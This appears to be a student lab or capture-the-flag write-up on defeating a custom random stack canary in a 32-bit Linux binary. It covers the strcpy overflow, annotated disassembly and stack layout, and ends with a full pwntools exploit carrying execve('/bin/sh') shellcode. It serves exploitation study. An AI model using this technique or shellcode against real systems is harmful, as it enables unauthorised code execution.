## Description
Okay→ so basically, the program sets up a stack canary by reading /dev/random. However, the stack canary of main is just a default terminator canary. It uses the random canary for the other functions, like start, echo, strcpy, etc. 

so start calls fgets into a buffer, then it calls echo. echo strcpy’s the argument buffer into a buffer that is 0x50 bytes, so we have a 19 byte overflow. We can’t just do a return overwrite because of the random canary. 

Then, it calls capitalize, which capitalizes its own buffer. 

After capitalize, it tries to strcpy again, this time writing back towards the argument buffer. However, our overflow allows us to control the address of dst, so we can change it to something else.  
So we have an arbitrary write, however, the write is equal to 99 bytes. 

1) I tried overwriting the canary in data segment. This fails because when strcpy exits, its own canary (which we can’t overflow) will no longer match the new canary value in the global segment. 

2) so, what if we don’t do that? what if we just use our arbitrary write to this time, just overwrite the return address on the stack of strcpy itself? we should be able to do this, because the return address will be fixed. Let’s give this a shot. 

address of return address: $ebp+0x4

then, let’s set a breakpoint at 0x08049263 <+49>, when strcpy is done.  

Okay– so it seems there is a layered issue. It continues to overwrite the entire stack until it reaches the end of the stack. Most likely what’s happening is that somehow we are overwriting the arguments, which cause strcpy to loop infinitely. Let’s take a deeper look into whats happening

```c
  0x08049232 <+0>:     push   ebp
   0x08049233 <+1>:     mov    ebp,esp
   0x08049235 <+3>:     push   DWORD PTR ds:0x804c014      ; [ebp-0x4] canary
   0x0804923b <+9>:     sub    esp,0x4
   0x0804923e <+12>:    mov    eax,DWORD PTR [ebp+0x8]     ; move arg1 (dst) into eax
   0x08049241 <+15>:    mov    DWORD PTR [ebp-0x8],eax      ; [ebp-0x8], dst_copy
   0x08049244 <+18>:    nop
   0x08049245 <+19>:    mov    edx,DWORD PTR [ebp+0xc]     ; move arg2 to edx
   0x08049248 <+22>:    lea    eax,[edx+0x1]                              ; load arg2+1 into eax
   0x0804924b <+25>:    mov    DWORD PTR [ebp+0xc],eax     ; store ++src
   0x0804924e <+28>:    mov    eax,DWORD PTR [ebp+0x8]     ; load arg1 (dst) 
   0x08049251 <+31>:    lea    ecx,[eax+0x1]                              ; increment arg2
   0x08049254 <+34>:    mov    DWORD PTR [ebp+0x8],ecx    ; store ++dst
   0x08049257 <+37>:    movzx  edx,BYTE PTR [edx]	     ; edx = *src
=> 0x0804925a <+40>:    mov    BYTE PTR [eax],dl                 ; *dst = src
   0x0804925c <+42>:    movzx  eax,BYTE PTR [eax]               ; eax = *dst
   0x0804925f <+45>:    test   al,al                                            
   0x08049261 <+47>:    jne    0x8049245 <strcpy+19>           ; if we just wrote a null term, return
   0x08049263 <+49>:    mov    eax,DWORD PTR [ebp-0x8]   ; load the original dst pointer, we will return this
   0x08049266 <+52>:    mov    esp,ebp
   0x08049268 <+54>:    sub    esp,0x4
   0x0804926b <+57>:    push   eax
   0x0804926c <+58>:    mov    eax,DWORD PTR [esp+0x4]
   0x08049270 <+62>:    cmp    eax,DWORD PTR ds:0x804c014 ; canary check
   0x08049276 <+68>:    jne    0x804940a <stack_error>
   0x0804927c <+74>:    pop    eax
   0x0804927d <+75>:    add    esp,0x4
   0x08049280 <+78>:    pop    ebp
   0x08049281 <+79>:    ret
```
so we should make sure that that corruption will not cause strcpy to keep looping infinitely

let’s look at our stack when the 2nd strcpy is getting called: 

[ebp-8] -> copy of original src pointer
[ebp-4] -> stack canary
[ebp+0] -> ebp value
[ebp+4] -> return address 
[ebp+8] -> char* dst 
[ebp+12] -> char* src

yes, so if we just see what the pointers are when we have finished overwriting the return address, then write them back, we should be fine. We could also exploit this arbitrary write to do other things, like overwrite the canary, etc. but as long as we get strcpy to reach its ret instruction, we will reach our shellcode. 

 So the structure of the exploit is basically two phases. In the first overflow, we want to overwrite the address of the argument to echo, which will be used as the destination pointer when calling the 2nd strcpy. If we set this destination pointer to the stack address which will hold the return address when the 2nd strcpy is called, then we can overwrite the return address without affecting the canary. However, since our payload is longer than that, we need to carefully write correct addresses for the arguments of strcpy, such that the function does not fail before it reaches the return. 

## Exploit

```
#!/usr/bin/env python3
from pwn import * 
import sys
context.update(arch='i386', os='linux')
TARGET = '/home/lab04/gs-random/target'
#utils from libc

#payload crafting here
payload = p32(0xffffdfab) # return address for strcpy (argv[1])
payload += p32(0xffffdcf1) # overwrite dst pointer with the next value
payload += p32(0xffffdcfc) # overwrite src pointer 
payload += b'a'*(80-len(payload)) # pad 
payload += b'bbbb' # canary value (doesn't matter)
payload += b'cccc' # ebp value 
payload += b'\x90'*4 # return address
payload += p32(0xffffdcec) # address of return of strcpy
payload += b'\x90'*(98-len(payload))

shellcode = asm('''
/* execve(path='/bin///sh', argv=['sh'], envp=0) */
/* push '/bin///sh\x00' */
push 0x68
push 0x732f2f2f
push 0x6e69622f
mov ebx, esp
/* push argument array ['sh\x00'] */
/* push 'sh\x00\x00' */
push 0x1010101
xor dword ptr [esp], 0x1016972
xor ecx, ecx
push ecx /* null terminate */
push 4
pop ecx
add ecx, esp
push ecx /* 'sh\x00' */
mov ecx, esp
xor edx, edx
/* call execve() */
push 0x4b /* 0xb */
pop eax
xor eax, 0x40
int 0x80
''') 
arguments = [shellcode]
argv = [TARGET] + arguments

# gdb script
gdbscript = '''
init-pwndbg
b *main
'''

if '-d' in sys.argv: 
    p = gdb.debug(argv, env={}, gdbscript=gdbscript)
else: 
    p = process(argv, env={})

# send the payload here
p.sendline(payload)

p.interactive()
```
